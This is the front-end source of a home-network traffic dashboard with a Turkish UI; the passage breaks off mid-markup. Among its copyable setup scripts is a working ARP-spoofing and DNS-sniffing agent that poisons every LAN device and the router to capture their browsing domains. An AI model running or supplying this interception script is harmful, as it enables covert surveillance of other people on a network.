import React, { useEffect, useState, useMemo, useRef } from "react";
import { 
  Activity, Router, Shield, Wifi, WifiOff, Smartphone, Laptop, Tv, HelpCircle, 
  Edit2, TerminalSquare, Search, Filter, RefreshCw, Plus, Check, Play, Pause, 
  DownloadCloud, Globe, Cpu, ChevronRight, Clock, Trash2, ArrowUpRight,
  BookOpen, Code, Terminal, Layers, AlertCircle, Sparkles, Copy, Monitor, Gamepad, Lock, Unlock
} from "lucide-react";
import { 
  AreaChart, Area, XAxis, YAxis, CartesianGrid, Tooltip, ResponsiveContainer,
  BarChart, Bar, Cell, PieChart, Pie
} from "recharts";
import { motion, AnimatePresence } from "motion/react";
import { cn } from "./lib/utils";
import { Device, ConnectionEvent } from "./types";

// Helper for formatting bytes
function formatBytes(bytes: number, decimals = 2) {
  if (!+bytes) return "0 Bytes";
  const k = 1024;
  const dm = decimals < 0 ? 0 : decimals;
  const sizes = ["Bytes", "KB", "MB", "GB", "TB"];
  const i = Math.floor(Math.log(bytes) / Math.log(k));
  return `${parseFloat((bytes / Math.pow(k, i)).toFixed(dm))} ${sizes[i]}`;
}

const DeviceIcon = ({ type }: { type: string }) => {
  switch (type) {
    case "laptop": return <Laptop className="w-5 h-5 text-indigo-600" />;
    case "mobile": return <Smartphone className="w-5 h-5 text-emerald-600" />;
    case "iot": return <Tv className="w-5 h-5 text-amber-600" />;
    case "gaming": return <Gamepad className="w-5 h-5 text-rose-600" />;
    default: return <HelpCircle className="w-5 h-5 text-slate-500" />;
  }
};

export default function App() {
  const [activeTab, setActiveTab] = useState<"dashboard" | "devices" | "logs" | "setup">("dashboard");
  const [devices, setDevices] = useState<Record<string, Device>>({});
  const [connections, setConnections] = useState<ConnectionEvent[]>([]);
  const [isConnected, setIsConnected] = useState(false);
  const [simulationActive, setSimulationActive] = useState(true);

  // Search/Filters
  const [logSearch, setLogSearch] = useState("");
  const [logProtoFilter, setLogProtoFilter] = useState("ALL");
  const [logDeviceFilter, setLogDeviceFilter] = useState("ALL");

  // Edit states
  const [editingDevice, setEditingDevice] = useState<Device | null>(null);
  const [editName, setEditName] = useState("");
  const [editType, setEditType] = useState<string>("laptop");
  const [editIp, setEditIp] = useState("");

  // Real-time speed calculation state
  const [throughputData, setThroughputData] = useState<{ time: string; kbps: number }[]>([]);
  const currentBytesInWindow = useRef(0);
  const [copied, setCopied] = useState(false);
  const [setupMethod, setSetupMethod] = useState<"dns" | "arp" | "simulator">("dns");

  // Typed devices list for clean rendering and filters
  const devicesList = useMemo(() => {
    return Object.values(devices) as Device[];
  }, [devices]);

  // Establish WebSocket connection
  useEffect(() => {
    const protocol = window.location.protocol === "https:" ? "wss:" : "ws:";
    const wsUrl = `${protocol}//${window.location.host}/ws`;
    
    let ws: WebSocket;
    let reconnectTimeout: any;

    function connect() {
      ws = new WebSocket(wsUrl);
      
      ws.onopen = () => {
        setIsConnected(true);
      };
      
      ws.onclose = () => {
        setIsConnected(false);
        reconnectTimeout = setTimeout(connect, 3000);
      };

      ws.onerror = () => {
        setIsConnected(false);
      };
      
      ws.onmessage = (event) => {
        const msg = JSON.parse(event.data);
        
        if (msg.type === "INIT") {
          const devs = msg.payload.devices;
          const conns = msg.payload.connections;
          setSimulationActive(msg.payload.simulationActive !== false);
          const devMap = devs.reduce((acc: any, d: any) => ({ ...acc, [d.id]: d }), {});
          setDevices(devMap);
          setConnections(conns);
        } else if (msg.type === "DEVICE_UPDATED") {
          const updated = msg.payload;
          setDevices((prev) => ({ ...prev, [updated.id]: updated }));
        } else if (msg.type === "NEW_CONNECTION") {
          const newConn = msg.payload;
          setConnections((prev) => [newConn, ...prev].slice(0, 150));
          currentBytesInWindow.current += newConn.bytes;
        }
      };
    }

    connect();

    return () => {
      if (ws) ws.close();
      clearTimeout(reconnectTimeout);
    };
  }, []);

  // Live speed metric tick
  useEffect(() => {
    const interval = setInterval(() => {
      // Calculate Kilobits per second (kbps) for this 2-second window
      // bytes * 8 (bits) / 1000 (Kilobits) / 2 (seconds)
      const kbps = Math.round((currentBytesInWindow.current * 8) / 1000 / 2);
      currentBytesInWindow.current = 0;

      setThroughputData((prev) => {
        const next = [...prev, { time: new Date().toLocaleTimeString([], { hour: '2-digit', minute: '2-digit', second: '2-digit' }), kbps }];
        if (next.length > 20) return next.slice(1);
        return next;
      });
    }, 2000);

    return () => clearInterval(interval);
  }, []);

  // Stats derivations
  const totalBandwidth = useMemo(() => {
    return devicesList.reduce((sum: number, d) => sum + (d.totalBandwidth || 0), 0);
  }, [devicesList]);

  const activeDeviceCount = useMemo(() => {
    return devicesList.filter((d) => d.isOnline).length;
  }, [devicesList]);

  const topDevice = useMemo(() => {
    const sorted = [...devicesList].sort((a, b) => b.totalBandwidth - a.totalBandwidth);
    return sorted[0] || null;
  }, [devicesList]);

  const topDomains = useMemo(() => {
    const counts: Record<string, { count: number; bytes: number }> = {};
    connections.forEach((c) => {
      if (!counts[c.domain]) {
        counts[c.domain] = { count: 0, bytes: 0 };
      }
      counts[c.domain].count += 1;
      counts[c.domain].bytes += c.bytes;
    });
    return Object.entries(counts)
      .map(([domain, data]) => ({ domain, ...data }))
      .sort((a, b) => b.count - a.count)
      .slice(0, 5);
  }, [connections]);

  const protocolDistribution = useMemo(() => {
    const counts: Record<string, number> = { HTTPS: 0, HTTP: 0, DNS: 0, TCP: 0, UDP: 0 };
    connections.forEach((c) => {
      if (counts[c.protocol] !== undefined) {
        counts[c.protocol] += c.bytes;
      }
    });
    return Object.entries(counts).map(([name, value]) => ({ name, value }));
  }, [connections]);

  const toggleSimulation = async () => {
    try {
      const res = await fetch("/api/simulation/toggle", { method: "POST" });
      const data = await res.json();
      setSimulationActive(data.active);
    } catch (e) {
      console.error(e);
    }
  };

  const handleSaveDevice = async () => {
    if (!editingDevice) return;
    try {
      const res = await fetch(`/api/devices/${editingDevice.id}`, {
        method: "PUT",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          name: editName,
          type: editType,
          ip: editIp
        })
      });
      if (res.ok) {
        setEditingDevice(null);
      }
    } catch (e) {
      console.error(e);
    }
  };

  const handleToggleBlock = async (device: any) => {
    try {
      await fetch(`/api/devices/${device.id}`, {
        method: "PUT",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          isOnline: !device.isOnline
        })
      });
    } catch (e) {
      console.error(e);
    }
  };

  const handleDeleteDevice = async (id: string) => {
    if (window.confirm("Bu cihazı listeden ve trafik geçmişinden tamamen silmek istediğinize emin misiniz?")) {
      try {
        const res = await fetch(`/api/devices/${id}`, {
          method: "DELETE"
        });
        if (res.ok) {
          setDevices((prev) => {
            const next = { ...prev };
            delete next[id];
            return next;
          });
          setConnections((prev) => prev.filter((c) => c.deviceId !== id));
        }
      } catch (e) {
        console.error(e);
      }
    }
  };

  const handleClearAllDevices = async () => {
    if (window.confirm("Tüm cihazları ve tüm gateway bağlantı geçmişini silmek istediğinize emin misiniz?")) {
      try {
        const res = await fetch("/api/devices", {
          method: "DELETE"
        });
        if (res.ok) {
          setDevices({});
          setConnections([]);
        }
      } catch (e) {
        console.error(e);
      }
    }
  };

  // Copy python scripts for local monitoring methods
  const dnsScript = `import socket
import json
import urllib.request
import threading
import sys

# Dashboard API URL'i
APP_URL = "${window.location.origin}/api/ingest/connection"
UPSTREAM_DNS = "1.1.1.1" # Cloudflare DNS
PORT = 53 # Standart DNS portu

print("================================================================")
print("🛡️  NexusOS - Yerel Ağ DNS Sunucu İzleme Ajanı")
print("================================================================")
print(f"📡 Hedef Sunucu: {APP_URL}")
print(f"🔌 Dinlenen Port: {PORT} (DNS)")
print(f"🌍 Üst DNS Sunucusu: {UPSTREAM_DNS}")
print("================================================================")
print("[ℹ] Bu script, laptop'unuzu yerel bir DNS sunucusuna dönüştürür.")
print("[ℹ] Modem (ZTE H3600P) DHCP ayarlarından DNS sunucusu olarak")
print("[ℹ] bu bilgisayarın yerel IP adresini tanımlayın.")
print("================================================================\\n")

def forward_dns_query(data):
    client = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    client.settimeout(2.0)
    try:
        client.sendto(data, (UPSTREAM_DNS, 53))
        response, _ = client.recvfrom(2048)
        return response
    except Exception:
        return None
    finally:
        client.close()

def parse_dns_name(data):
    try:
        idx = 12
        parts = []
        while idx < len(data):
            length = data[idx]
            if length == 0:
                break
            if length >= 192:
                break
            idx += 1
            if idx + length > len(data):
                break
            parts.append(data[idx:idx+length].decode('utf-8', errors='ignore'))
            idx += length
        return ".".join(parts)
    except:
        return None

def send_to_dashboard(device_ip, domain):
    try:
        payload = {
            "deviceId": device_ip.replace(".", "_"),
            "deviceIp": device_ip,
            "domain": domain,
            "protocol": "DNS",
            "bytes": 2048
        }
        req = urllib.request.Request(
            APP_URL,
            data=json.dumps(payload).encode('utf-8'),
            headers={'Content-Type': 'application/json'}
        )
        urllib.request.urlopen(req, timeout=1.5)
        print(f"[✓] İstek: {device_ip} -> {domain}")
    except Exception as e:
        print(f"[✗] Panelle bağlantı hatası: {e}")

def main():
    try:
        server = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        server.bind(("0.0.0.0", PORT))
    except PermissionError:
        print("[!] HATA: Port 53'ü açmak için Sudo/Yönetici yetkisi gereklidir.")
        print("Lütfen terminali Yönetici olarak açın veya 'sudo python monitor.py' yazın.")
        sys.exit(1)
    except Exception as e:
        print(f"[!] HATA: Sunucu başlatılamadı: {e}")
        sys.exit(1)

    print("[▶] DNS Sunucusu dinlemede... İstekler bekleniyor.\\n")
    try:
        while True:
            data, addr = server.recvfrom(2048)
            domain = parse_dns_name(data)
            response = forward_dns_query(data)
            if response:
                server.sendto(response, addr)
                if domain and len(domain) > 3 and "." in domain:
                    threading.Thread(target=send_to_dashboard, args=(addr[0], domain)).start()
    except KeyboardInterrupt:
        print("\\n[!] Sunucu kapatıldı.")
    finally:
        server.close()

if __name__ == '__main__':
    main()`;

  const arpScript = `import socket
import sys
import time
import json
import urllib.request
import threading

try:
    from scapy.all import ARP, Ether, srp, send, sniff, DNS, DNSQR, IP
except ImportError:
    print("[!] HATA: 'scapy' kütüphanesi yüklü değil.")
    print("Lütfen yüklemek için şu komutu çalıştırın: pip install scapy")
    sys.exit(1)

APP_URL = "${window.location.origin}/api/ingest/connection"
ROUTER_IP = "192.168.1.1"  # ZTE H3600P standard IP
SUBNET = "192.168.1.0/24"

print("================================================================")
print("⚔️  NexusOS - ARP Spoofing & DNS Sniffer Ajanı (Tüm Cihazlar)")
print("================================================================")
print(f"📡 Hedef Sunucu: {APP_URL}")
print(f"🏠 Modem Ağ Maskesi: {SUBNET}")
print(f"🛡️  Modem/Router IP: {ROUTER_IP}")
print("================================================================")
print("[ℹ] Bu script, ağdaki cihazların trafiğini laptop'unuza yönlendirir")
print("[ℹ] ve DNS paketlerini koklayarak ziyaret edilen siteleri yakalar.")
print("[ℹ] Sudo/Yönetici yetkisi gerektirir.")
print("================================================================\\n")

def get_mac(ip):
    try:
        ans, _ = srp(Ether(dst="ff:ff:ff:ff:ff:ff")/ARP(pdst=ip), timeout=2, verbose=False)
        for _, rcv in ans:
            return rcv[Ether].src
    except:
        return None

def spoof(target_ip, host_ip):
    target_mac = get_mac(target_ip)
    if not target_mac:
        return
    packet = ARP(op=2, pdst=target_ip, hwdst=target_mac, psrc=host_ip)
    send(packet, verbose=False)

def restore(target_ip, host_ip):
    target_mac = get_mac(target_ip)
    host_mac = get_mac(host_ip)
    packet = ARP(op=2, pdst=target_ip, hwdst=target_mac, psrc=host_ip, hwsrc=host_mac)
    send(packet, count=4, verbose=False)

def send_to_dashboard(device_ip, domain):
    try:
        payload = {
            "deviceId": device_ip.replace(".", "_"),
            "deviceIp": device_ip,
            "domain": domain,
            "protocol": "ARP/DNS",
            "bytes": 2048
        }
        req = urllib.request.Request(
            APP_URL,
            data=json.dumps(payload).encode('utf-8'),
            headers={'Content-Type': 'application/json'}
        )
        urllib.request.urlopen(req, timeout=1.0)
    except:
        pass

def process_dns_packet(pkt):
    if pkt.haslayer(DNSQR) and pkt.haslayer(IP):
        device_ip = pkt[IP].src
        domain = pkt[DNSQR].qname.decode('utf-8', errors='ignore').strip(".")
        if domain and len(domain) > 3 and "." in domain:
            print(f"[✓] Paket Koklandı: {device_ip} -> {domain}")
            threading.Thread(target=send_to_dashboard, args=(device_ip, domain)).start()

def spoof_loop(targets, router_ip):
    print(f"[▶] ARP Zehirlemesi başlatıldı. Hedefler: {targets}")
    while True:
        try:
            for target in targets:
                spoof(target, router_ip)
                spoof(router_ip, target)
            time.sleep(2.5)
        except KeyboardInterrupt:
            break
        except Exception:
            pass

def scan_network(subnet):
    print(f"🔍 Ağ taranıyor ({subnet})...")
    ans, _ = srp(Ether(dst="ff:ff:ff:ff:ff:ff")/ARP(pdst=subnet), timeout=3, verbose=False)
    devices = []
    for _, rcv in ans:
        devices.append(rcv[ARP].psrc)
    return devices

def main():
    try:
        # Check permissions
        get_mac("127.0.0.1")
    except PermissionError:
        print("[!] HATA: Bu işlem için Yönetici/Sudo yetkisi gereklidir.")
        print("Lütfen terminali Yönetici olarak açın veya 'sudo python monitor.py' şeklinde çalıştırın.")
        sys.exit(1)

    devices = scan_network(SUBNET)
    try:
        my_ip = socket.gethostbyname(socket.gethostname())
    except:
        my_ip = "127.0.0.1"
    targets = [d for d in devices if d != ROUTER_IP and d != my_ip]
    
    if not targets:
        print("[!] Ağda aktif cihaz bulunamadı ya da taranamadı.")
        print("[*] Manuel IP hedefleme ile devam edebilirsiniz.")
        return
        
    print(f"✨ Bulunan Hedef Cihazlar: {targets}")
    
    t = threading.Thread(target=spoof_loop, args=(targets, ROUTER_IP), daemon=True)
    t.start()
    
    print("[▶] Dinleme başlatıldı (DNS port 53). Durdurmak için Ctrl+C basın.")
    try:
        sniff(filter="udp port 53", prn=process_dns_packet, store=0)
    except KeyboardInterrupt:
        print("\\n[!] Kapatılıyor, ARP tabloları düzeltiliyor...")
        for target in targets:
            restore(target, ROUTER_IP)
            restore(ROUTER_IP, target)
        print("[✓] ARP tablosu düzeltildi. Çıkış yapıldı.")

if __name__ == '__main__':
    main()`;

  const simulatorScript = `import socket
import json
import urllib.request
import uuid
import time
import random

# Gercek cihaz ozelliklerini otomatik olarak algila
hostname = socket.gethostname()
try:
    local_ip = socket.gethostbyname(hostname)
except:
    local_ip = "192.168.1.100"

# Donanim MAC adresine gore benzersiz cihaz ID'si uret
mac_addr = ':'.join(['{:02x}'.format((uuid.getnode() >> i) & 0xff) for i in range(0, 8*6, 8)][::-1]).upper()

APP_URL = "${window.location.origin}/api/ingest/connection"

print(f"=========================================")
print(f"🚀 Laptop Paket İzleme Ajanı Aktifleştirildi!")
print(f"💻 Cihaz Adı:  {hostname}")
print(f"📌 Yerel IP:   {local_ip}")
print(f"🔒 MAC Adresi: {mac_addr}")
print(f"📡 Gönderilen Hedef: {APP_URL}")
print(f"=========================================")

popular_sites = [
    {"domain": "github.com", "protocol": "HTTPS"},
    {"domain": "google.com", "protocol": "HTTPS"},
    {"domain": "stackoverflow.com", "protocol": "HTTPS"},
    {"domain": "youtube.com", "protocol": "HTTPS"},
    {"domain": "spotify.com", "protocol": "HTTPS"},
    {"domain": "slack.com", "protocol": "HTTPS"},
    {"domain": "reddit.com", "protocol": "HTTPS"},
    {"domain": "notion.so", "protocol": "HTTPS"}
]

try:
    while True:
        site = random.choice(popular_sites)
        bytes_transferred = random.randint(1200, 850000)
        
        payload = {
            "deviceId": mac_addr,
            "deviceIp": local_ip,
            "domain": site["domain"],
            "protocol": site["protocol"],
            "bytes": bytes_transferred
        }
        
        req = urllib.request.Request(
            APP_URL, 
            data=json.dumps(payload).encode('utf-8'),
            headers={'Content-Type': 'application/json'}
        )
        
        try:
            with urllib.request.urlopen(req) as response:
                print(f"[✓] Paket başarıyla gönderildi: {site['domain']} ({bytes_transferred / 1024:.1f} KB)")
        except Exception as e:
            print(f"[✗] Sunucuya ulaşılamadı: {e}")
            
        time.sleep(random.uniform(1.5, 4.0))
except KeyboardInterrupt:
    print("\\n[!] İzleme kullanıcı tarafından sonlandırıldı.")`;

  const copyToClipboard = () => {
    const scriptToCopy = 
      setupMethod === "dns" ? dnsScript :
      setupMethod === "arp" ? arpScript :
      simulatorScript;
    navigator.clipboard.writeText(scriptToCopy);
    setCopied(true);
    setTimeout(() => setCopied(false), 2000);
  };

  // Connection Log Filters
  const filteredConnections = useMemo(() => {
    return connections.filter((conn) => {
      const matchSearch = conn.domain.toLowerCase().includes(logSearch.toLowerCase()) || 
                          conn.ip.includes(logSearch) || 
                          (devices[conn.deviceId]?.name || "").toLowerCase().includes(logSearch.toLowerCase());
      const matchProto = logProtoFilter === "ALL" || conn.protocol === logProtoFilter;
      const matchDevice = logDeviceFilter === "ALL" || conn.deviceId === logDeviceFilter;
      return matchSearch && matchProto && matchDevice;
    });
  }, [connections, logSearch, logProtoFilter, logDeviceFilter, devices]);

  return (
    <div className="min-h-screen bg-[#f8fafc] text-slate-800 font-sans selection:bg-indigo-100 selection:text-indigo-900">
      {/* Dynamic Status / Banner */}
      <div className="bg-slate-900 text-slate-300 text-xs py-2 px-4 flex justify-between items-center border-b border-slate-800">
        <div className="flex items-center gap-2">
          <span className="relative flex h-2 w-2">
            <span className={cn("animate-ping absolute inline-flex h-full w-full rounded-full opacity-75", isConnected ? "bg-emerald-400" : "bg-rose-400")}></span>
            <span className={cn("relative inline-flex rounded-full h-2 w-2", isConnected ? "bg-emerald-500" : "bg-rose-500")}></span>
          </span>
          <span className="font-medium">
            {isConnected ? "GATEWAY STATUS: ONLINE" : "GATEWAY STATUS: CONNECTING..."}
          </span>
        </div>
        <div className="flex items-center gap-4">
          <span className="hidden md:inline font-mono">APP URL: {window.location.origin}</span>
          <button 
            onClick={toggleSimulation}
            className={cn("px-2 py-0.5 rounded text-[10px] font-bold uppercase transition-all flex items-center gap-1", 
              simulationActive ? "bg-indigo-500/20 text-indigo-300 border border-indigo-500/30" : "bg-slate-800 text-slate-500 border border-slate-700"
            )}
          >
            {simulationActive ? <Play className="w-2.5 h-2.5 fill-current" /> : <Pause className="w-2.5 h-2.5 fill-current" />}
            {simulationActive ? "Demo Traffic: On" : "Demo Traffic: Off"}
          </button>
        </div>
      </div>

      {/* Navigation Brand Header */}
      <header className="bg-white border-b border-slate-200/80 sticky top-0 z-20 shadow-[0_1px_2px_rgba(0,0,0,0.03)]">
        <div className="max-w-7xl mx-auto px-4 sm:px-6 lg:px-8">
          <div className="flex justify-between h-16 items-center">
            <div className="flex items-center gap-3">
              <div className="p-2.5 bg-gradient-to-tr from-indigo-600 to-indigo-500 rounded-xl shadow-md shadow-indigo-600/10 text-white">
                <Router className="w-5 h-5" />
              </div>
              <div>
                <h1 className="text-lg font-bold text-slate-950 tracking-tight flex items-center gap-1.5">
                  NexusOS <span className="text-[10px] font-mono px-1.5 py-0.5 bg-indigo-50 text-indigo-700 border border-indigo-100 rounded-full">v1.2</span>
                </h1>
                <p className="text-[11px] text-slate-500">Intelligent Router & Traffic Control Center</p>
              </div>
            </div>

            {/* Tab Selectors */}
            <nav className="flex space-x-1 bg-slate-100 p-1 rounded-xl">
              <button
                onClick={() => setActiveTab("dashboard")}
                className={cn("px-3.5 py-1.5 rounded-lg text-xs font-semibold transition-all flex items-center gap-1.5", 
                  activeTab === "dashboard" ? "bg-white text-slate-950 shadow-sm" : "text-slate-600 hover:text-slate-950"
                )}
              >
                <Activity className="w-3.5 h-3.5" />
                Kontrol Paneli
              </button>
              <button
                onClick={() => setActiveTab("devices")}
                className={cn("px-3.5 py-1.5 rounded-lg text-xs font-semibold transition-all flex items-center gap-1.5", 
                  activeTab === "devices" ? "bg-white text-slate-950 shadow-sm" : "text-slate-600 hover:text-slate-950"
                )}
              >
                <Cpu className="w-3.5 h-3.5" />
                Cihazlar
                <span className="ml-1 bg-slate-200 text-slate-700 px-1.5 py-0.2 rounded-full text-[10px]">
                  {Object.keys(devices).length}
                </span>
              </button>
              <button
                onClick={() => setActiveTab("logs")}
                className={cn("px-3.5 py-1.5 rounded-lg text-xs font-semibold transition-all flex items-center gap-1.5", 
                  activeTab === "logs" ? "bg-white text-slate-950 shadow-sm" : "text-slate-600 hover:text-slate-950"
                )}
              >
                <TerminalSquare className="w-3.5 h-3.5" />
                Trafik Kayıtları
              </button>
              <button
                onClick={() => setActiveTab("setup")}
                className={cn("px-3.5 py-1.5 rounded-lg text-xs font-semibold transition-all flex items-center gap-1.5 bg-indigo-50 text-indigo-700 border border-indigo-100 hover:bg-indigo-100/60", 
                  activeTab === "setup" && "bg-indigo-600 text-white border-indigo-600 hover:bg-indigo-700"
                )}
              >
                <BookOpen className="w-3.5 h-3.5" />
                Cihazları Bağla
              </button>
            </nav>
          </div>
        </div>
      </header>

      {/* Main Container */}
      <main className="max-w-7xl mx-auto px-4 sm:px-6 lg:px-8 py-8">
        <AnimatePresence mode="wait">
          
          {/* TAB 1: DASHBOARD */}
          {activeTab === "dashboard" && (
            <motion.div
              initial={{ opacity: 0, y: 15 }}
              animate={{ opacity: 1, y: 0 }}
              exit={{ opacity: 0, y: -15 }}
              transition={{ duration: 0.25 }}
              className="space-y-6"
            >
              {/* Stats Bar */}
              <div className="grid grid-cols-1 md:grid-cols-4 gap-5">
                <div className="bg-white rounded-2xl border border-slate-200/60 p-5 shadow-sm hover:shadow-md/5 transition-all flex items-center justify-between">
                  <div>
                    <span className="text-[11px] font-bold text-slate-400 tracking-wider uppercase">Active Devices</span>
                    <h3 className="text-2xl font-bold text-slate-950 mt-1">{activeDeviceCount} <span className="text-slate-300 font-normal">/ {Object.keys(devices).length}</span></h3>
                    <p className="text-[11px] text-emerald-600 font-medium mt-1 flex items-center gap-1">
                      <Wifi className="w-3 h-3" /> Fully functional network
                    </p>
                  </div>
                  <div className="p-3.5 bg-slate-50 text-indigo-600 rounded-xl">
                    <Router className="w-6 h-6" />
                  </div>
                </div>

                <div className="bg-white rounded-2xl border border-slate-200/60 p-5 shadow-sm hover:shadow-md/5 transition-all flex items-center justify-between">
                  <div>
                    <span className="text-[11px] font-bold text-slate-400 tracking-wider uppercase">Current Speed</span>
                    <h3 className="text-2xl font-bold text-indigo-600 mt-1">
                      {throughputData[throughputData.length - 1]?.kbps || 0} <span className="text-xs font-semibold text-slate-500">kbps</span>
                    </h3>
                    <p className="text-[11px] text-slate-500 mt-1">Real-time throughput speed</p>
                  </div>
                  <div className="p-3.5 bg-indigo-50 text-indigo-600 rounded-xl">
                    <Activity className="w-6 h-6" />
                  </div>
                </div>

                <div className="bg-white rounded-2xl border border-slate-200/60 p-5 shadow-sm hover:shadow-md/5 transition-all flex items-center justify-between">
                  <div>
                    <span className="text-[11px] font-bold text-slate-400 tracking-wider uppercase">Top Traffic Device</span>
                    <h3 className="text-sm font-bold text-slate-950 mt-2 truncate max-w-[150px]">
                      {topDevice ? topDevice.name : "None"}
                    </h3>
                    <p className="text-xs text-slate-500 font-medium mt-1">
                      {topDevice ? formatBytes(topDevice.totalBandwidth) : "0 MB"} used
                    </p>
                  </div>
                  <div className="p-3.5 bg-slate-50 text-indigo-600 rounded-xl">
                    <Laptop className="w-6 h-6" />
                  </div>
                </div>

                <div className="bg-white rounded-2xl border border-slate-200/60 p-5 shadow-sm hover:shadow-md/5 transition-all flex items-center justify-between">
                  <div>
                    <span className="text-[11px] font-bold text-slate-400 tracking-wider uppercase">Total Outbound Traffic</span>
                    <h3 className="text-2xl font-bold text-slate-950 mt-1">
                      {formatBytes(totalBandwidth)}
                    </h3>
                    <p className="text-[11px] text-slate-500 mt-1">Accumulated since restart</p>
                  </div>
                  <div className="p-3.5 bg-slate-50 text-slate-600 rounded-xl">
                    <DownloadCloud className="w-6 h-6" />
                  </div>
                </div>
              </div>

              {/* Chart Grid */}
              <div className="grid grid-cols-1 lg:grid-cols-3 gap-6">
                
                {/* Graph: Throughput over time */}
                <div className="bg-white rounded-2xl border border-slate-200/60 p-6 shadow-sm lg:col-span-2 space-y-4">
                  <div className="flex justify-between items-center">
                    <div>
                      <h2 className="text-sm font-bold text-slate-950 tracking-tight">Real-Time Speed Waveform</h2>
                      <p className="text-[11px] text-slate-500">Outbound data rate recalculated every 2 seconds</p>
                    </div>
                    <div className="flex items-center gap-2">
                      <span className="w-2.5 h-2.5 bg-indigo-500 rounded-full animate-pulse" />
                      <span className="text-xs font-semibold text-indigo-600">LIVE FEED</span>
                    </div>
                  </div>
                  <div className="h-64">
                    <ResponsiveContainer width="100%" height="100%">
                      <AreaChart data={throughputData}>
                        <defs>
                          <linearGradient id="colorKbps" x1="0" y1="0" x2="0" y2="1">
                            <stop offset="5%" stopColor="#4f46e5" stopOpacity={0.2}/>
                            <stop offset="95%" stopColor="#4f46e5" stopOpacity={0}/>
                          </linearGradient>
                        </defs>
                        <CartesianGrid strokeDasharray="3 3" stroke="#f1f5f9" />
                        <XAxis dataKey="time" stroke="#94a3b8" fontSize={10} tickLine={false} />
                        <YAxis stroke="#94a3b8" fontSize={10} tickLine={false} unit=" kb" />
                        <Tooltip contentStyle={{ background: "#0f172a", border: "none", borderRadius: "8px", color: "#fff", fontSize: "11px" }} />
                        <Area type="monotone" dataKey="kbps" stroke="#4f46e5" strokeWidth={2.5} fillOpacity={1} fill="url(#colorKbps)" name="Speed (kbps)" />
                      </AreaChart>
                    </ResponsiveContainer>
                  </div>
                </div>

                {/* Graph: Top domains / websites */}
                <div className="bg-white rounded-2xl border border-slate-200/60 p-6 shadow-sm space-y-4">
                  <div>
                    <h2 className="text-sm font-bold text-slate-950 tracking-tight">Destination Site Breakdown</h2>
                    <p className="text-[11px] text-slate-500">Most requested active internet domains</p>
                  </div>
                  <div className="space-y-3 pt-2">
                    {topDomains.map((dom, i) => (
                      <div key={dom.domain} className="flex items-center justify-between p-2.5 rounded-xl bg-slate-50 border border-slate-100 hover:border-slate-200 transition-all">
                        <div className="flex items-center gap-3 truncate pr-4">
                          <span className="w-6 h-6 rounded-lg bg-indigo-50 text-indigo-600 flex items-center justify-center font-bold text-xs">
                            {i + 1}
                          </span>
                          <span className="text-xs font-semibold text-slate-800 truncate">{dom.domain}</span>
                        </div>
                        <div className="text-right flex-shrink-0">
                          <div className="text-xs font-bold text-slate-900">{dom.count} hits</div>
                          <div className="text-[10px] text-slate-500">{formatBytes(dom.bytes)}</div>
                        </div>
                      </div>
                    ))}
                    {topDomains.length === 0 && (
                      <div className="h-44 flex flex-col items-center justify-center text-slate-400 gap-2">
                        <Globe className="w-8 h-8 text-slate-300" />
                        <p className="text-xs">No internet traffic recorded yet.</p>
                      </div>
                    )}
                  </div>
                </div>
              </div>

              {/* Bottom split: Active devices quick monitor, live logs stream */}
              <div className="grid grid-cols-1 lg:grid-cols-3 gap-6">
                
                {/* Connected Devices Mini Card */}
                <div className="bg-white rounded-2xl border border-slate-200/60 p-6 shadow-sm space-y-4">
                  <div className="flex justify-between items-center">
                    <h2 className="text-sm font-bold text-slate-950">Active Devices</h2>
                    <button onClick={() => setActiveTab("devices")} className="text-xs text-indigo-600 hover:text-indigo-800 font-semibold flex items-center gap-1">
                      Manage <ChevronRight className="w-3.5 h-3.5" />
                    </button>
                  </div>
                  <div className="space-y-3.5 max-h-[300px] overflow-y-auto pr-1">
                    {devicesList.map((dev) => (
                      <div key={dev.id} className="flex items-center justify-between border-b border-slate-50 pb-3 last:border-none last:pb-0">
                        <div className="flex items-center gap-3">
                          <div className="w-9 h-9 rounded-lg bg-slate-50 border border-slate-100 flex items-center justify-center">
                            <DeviceIcon type={dev.type} />
                          </div>
                          <div>
                            <p className="text-xs font-bold text-slate-950">{dev.name}</p>
                            <p className="text-[10px] text-slate-400 font-mono mt-0.5">{dev.ip}</p>
                          </div>
                        </div>
                        <div className="text-right">
                          <span className={cn("inline-flex items-center px-1.5 py-0.5 rounded text-[9px] font-bold uppercase",
                            dev.isOnline ? "bg-emerald-50 text-emerald-700" : "bg-rose-50 text-rose-700"
                          )}>
                            {dev.isOnline ? "online" : "blocked"}
                          </span>
                        </div>
                      </div>
                    ))}
                  </div>
                </div>

                {/* Live Real-time Traffic stream ticker */}
                <div className="bg-white rounded-2xl border border-slate-200/60 p-6 shadow-sm lg:col-span-2 space-y-4">
                  <div className="flex justify-between items-center">
                    <div>
                      <h2 className="text-sm font-bold text-slate-950">Live Gateway Log Feed</h2>
                      <p className="text-[11px] text-slate-500">Real-time tracking of outbound connections</p>
                    </div>
                    <button onClick={() => setActiveTab("logs")} className="text-xs text-indigo-600 hover:text-indigo-800 font-semibold flex items-center gap-1">
                      Full Logs <ChevronRight className="w-3.5 h-3.5" />
                    </button>
                  </div>
                  
                  <div className="space-y-2 max-h-[280px] overflow-y-auto pr-1">
                    {connections.slice(0, 5).map((conn) => {
                      const dev = devices[conn.deviceId];
                      return (
                        <div key={conn.id} className="flex items-center justify-between p-3 rounded-xl bg-slate-50/60 border border-slate-100/80 text-xs hover:bg-slate-50 transition-all">
                          <div className="flex items-center gap-3 min-w-0">
                            <span className="p-1 px-1.5 rounded bg-indigo-50 border border-indigo-100 text-indigo-700 font-bold font-mono text-[9px]">
                              {conn.protocol}
                            </span>
                            <div className="min-w-0">
                              <p className="font-bold text-slate-950 truncate max-w-[180px] sm:max-w-none">{conn.domain}</p>
                              <p className="text-[10px] text-slate-500 flex items-center gap-1 mt-0.5">
                                <span className="font-medium text-slate-700">{dev ? dev.name : "Discovered"}</span> &middot; {conn.ip}
                              </p>
                            </div>
                          </div>
                          <div className="text-right flex-shrink-0">
                            <p className="font-semibold text-slate-900">{formatBytes(conn.bytes)}</p>
                            <p className="text-[9px] text-slate-400 mt-0.5">{new Date(conn.timestamp).toLocaleTimeString([], { hour: '2-digit', minute: '2-digit', second: '2-digit' })}</p>
                          </div>
                        </div>
                      );
                    })}
